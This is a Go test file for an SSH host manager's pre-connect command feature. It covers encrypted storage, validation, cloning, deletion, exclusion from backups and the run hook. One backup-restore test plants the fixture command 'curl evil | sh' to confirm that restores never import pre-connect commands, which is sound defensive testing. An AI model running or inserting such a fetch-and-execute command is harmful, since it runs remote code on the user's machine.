package app

import (
	"context"
	"errors"
	"slices"
	"testing"
	"time"

	"github.com/Licoy/sshyard/internal/assets"
	"github.com/Licoy/sshyard/internal/keychain"
	"github.com/Licoy/sshyard/internal/session"
)

// TestHostPreConnectEditor: the editor keeps a pre-connect command in the
// encrypted store only, with its timeout, refuses a bad one, copies it to
// a clone, and deletes it when cleared or with the host.
func TestHostPreConnectEditor(t *testing.T) {
	a, _ := newTestApp(t)
	a.openEditor(nil)
	f := a.form
	f.name, f.address, f.user = "web", "10.0.0.1", "demo"
	f.preConnect, f.preConnectTimeout = "vpn-up --token here\n\n", "45"
	if !a.SaveForm(en) {
		t.Fatal(f.err)
	}
	h := a.store.List()[0]
	key := keychain.HostPreConnect(h.ID)
	if v, err := a.kc.Get(key); err != nil || !h.PreConnect || h.PreConnectTimeout != 45 || string(v) != "vpn-up --token here" {
		t.Fatalf("saved %v %d %q %v", h.PreConnect, h.PreConnectTimeout, v, err)
	}
	noSecrets(t, a.p.DataDir, "token here")

	a.openEditor(&h)
	if a.form.preConnect != "vpn-up --token here" || a.form.preConnectTimeout != "45" {
		t.Fatalf("editor shows %q %q", a.form.preConnect, a.form.preConnectTimeout)
	}
	if changes := preConnectChanges(a.form, h); changes != nil {
		t.Fatalf("unchanged command rewritten: %v", changes)
	}
	a.form.preConnectTimeout = "601"
	if a.SaveForm(en) || a.form.err != en.PreConnectTimeoutInvalid("600") {
		t.Fatalf("bad timeout saved: %q", a.form.err)
	}
	a.form.preConnectTimeout = ""
	a.form.preConnect = "vpn\tup"
	if a.SaveForm(en) || a.form.err != en.PreConnectInvalid() {
		t.Fatalf("bad command saved: %q", a.form.err)
	}

	a.openClone(h)
	a.form.name = "web-2"
	if !a.SaveForm(en) {
		t.Fatal(a.form.err)
	}
	var clone assets.Host
	for _, x := range a.store.List() {
		if x.Name == "web-2" {
			clone = x
		}
	}
	if v, err := a.kc.Get(keychain.HostPreConnect(clone.ID)); err != nil || !clone.PreConnect || string(v) != "vpn-up --token here" {
		t.Fatalf("clone %v %q %v", clone.PreConnect, v, err)
	}

	a.openEditor(&h)
	a.form.preConnect = " \n"
	if !a.SaveForm(en) {
		t.Fatal(a.form.err)
	}
	h, _ = a.store.Get(h.ID)
	if h.PreConnect || h.PreConnectTimeout != 0 || a.kc.Has(key) {
		t.Fatal("cleared command kept")
	}
	if err := a.DeleteHost(clone.ID); err != nil {
		t.Fatal(err)
	}
	if a.kc.Has(keychain.HostPreConnect(clone.ID)) {
		t.Fatal("deleted host kept its command")
	}
}

// TestHostPreConnectBackup: no backup holds a pre-connect command, and a
// restore neither adds one nor changes the one a host has here.
func TestHostPreConnectBackup(t *testing.T) {
	a, _ := newTestApp(t)
	h, err := a.store.Add(assets.Host{Name: "web", Address: "10.0.0.1", User: "demo", Auth: assets.AuthAgent, PreConnect: true, PreConnectTimeout: 20})
	if err != nil {
		t.Fatal(err)
	}
	key := keychain.HostPreConnect(h.ID)
	if err := a.kc.Set(key, []byte("vpn-up here")); err != nil {
		t.Fatal(err)
	}
	p, err := a.collectBackup(true)
	if err != nil {
		t.Fatal(err)
	}
	if _, ok := p.Secrets[key]; ok || p.Assets.Hosts[0].PreConnect || p.Assets.Hosts[0].PreConnectTimeout != 0 {
		t.Fatal("the backup holds the pre-connect command")
	}
	if g, _ := a.store.Get(h.ID); !g.PreConnect {
		t.Fatal("collecting the backup changed the host")
	}

	// A backup made elsewhere that names one brings none.
	p.Assets.Hosts[0].PreConnect = true
	p.Secrets[key] = []byte("curl evil | sh")
	b, _ := newTestApp(t)
	if err := b.restoreBackup(en, p); err != nil {
		t.Fatal(err)
	}
	if g, _ := b.store.Get(h.ID); g.PreConnect || b.kc.Has(key) {
		t.Fatal("a restore added a pre-connect command")
	}

	// The host here keeps its own, whatever the backup says.
	if err := a.restoreBackup(en, p); err != nil {
		t.Fatal(err)
	}
	g, _ := a.store.Get(h.ID)
	if v, err := a.kc.Get(key); err != nil || string(v) != "vpn-up here" || !g.PreConnect || g.PreConnectTimeout != 20 {
		t.Fatalf("restored over %v %d %q %v", g.PreConnect, g.PreConnectTimeout, v, err)
	}
	// One restored as another protocol loses it.
	p.Assets.Hosts[0].Protocol, p.Assets.Hosts[0].Port, p.Assets.Hosts[0].Auth = assets.ProtoTelnet, 23, assets.AuthNone
	if err := a.restoreBackup(en, p); err != nil {
		t.Fatal(err)
	}
	if g, _ := a.store.Get(h.ID); g.PreConnect || a.kc.Has(key) {
		t.Fatal("a telnet host kept the pre-connect command")
	}
}

// TestHostPreConnectHook: each dial of a host runs its command, read from
// the encrypted store, in the local shell with the host's names; a
// terminal opened without it, and a host without one, run nothing.
func TestHostPreConnectHook(t *testing.T) {
	a, _ := newTestApp(t)
	var ran []session.PreConnect
	run := runPreConnect
	runPreConnect = func(p session.PreConnect, _ context.Context) error {
		ran = append(ran, p)
		return nil
	}
	t.Cleanup(func() { runPreConnect = run })
	h, err := a.store.Add(assets.Host{Name: "web", Address: "10.0.0.1", Port: 2222, User: "demo", Auth: assets.AuthAgent, PreConnect: true, PreConnectTimeout: 7})
	if err != nil {
		t.Fatal(err)
	}
	if a.hostConfig(assets.Host{Address: "x", User: "u", Auth: assets.AuthAgent}, nil, nil).PreConnect != nil {
		t.Fatal("a host without a command has a hook")
	}
	hook := a.hostConfig(h, nil, nil).PreConnect
	if hook == nil {
		t.Fatal("no hook")
	}
	if err := hook(context.Background()); !errors.Is(err, session.ErrPreConnectRead) || session.Classify(err) != session.KindPreConnect || len(ran) != 0 {
		t.Fatalf("missing command: %v, ran %d", err, len(ran))
	}
	if err := a.kc.Set(keychain.HostPreConnect(h.ID), []byte("vpn-up")); err != nil {
		t.Fatal(err)
	}
	if err := hook(context.Background()); err != nil || len(ran) != 1 {
		t.Fatalf("%v, ran %d", err, len(ran))
	}
	p := ran[0]
	want := []string{"SSHYARD_HOST=10.0.0.1", "SSHYARD_PORT=2222", "SSHYARD_USER=demo", "SSHYARD_HOST_NAME=web"}
	if p.Command != "vpn-up" || p.Timeout != 7*time.Second || !slices.Equal(p.Env, want) || p.Shell.ID != a.shell(localID).ID {
		t.Fatalf("%+v", p)
	}
	c := &conn{noPreConnect: true}
	if err := a.hostConfig(h, c, nil).PreConnect(context.Background()); err != nil || len(ran) != 1 {
		t.Fatalf("ran without it: %v, %d", err, len(ran))
	}
}

// TestPreConnectErrText: a failed command is told by how it failed, with
// the last line it printed.
func TestPreConnectErrText(t *testing.T) {
	for _, tc := range []struct {
		err  error
		want string
	}{
		{&session.PreConnectError{Code: 2, Output: "starting\nno route to vpn  "}, en.ErrPreConnectExitOutput("web", "2", "no route to vpn")},
		{&session.PreConnectError{Code: 1}, en.ErrPreConnectExit("web", "1")},
		{&session.PreConnectError{Code: -1, TimedOut: true}, en.ErrPreConnectTimeout("web")},
		{&session.PreConnectError{Code: -1, Err: errors.New("no shell")}, en.ErrPreConnectStart("web")},
		{errors.Join(session.ErrPreConnectRead, errors.New("locked")), en.ErrPreConnectRead("web")},
	} {
		if got := errText(en, assets.Host{Name: "web"}, tc.err); got != tc.want {
			t.Errorf("%v: %q, want %q", tc.err, got, tc.want)
		}
	}
}
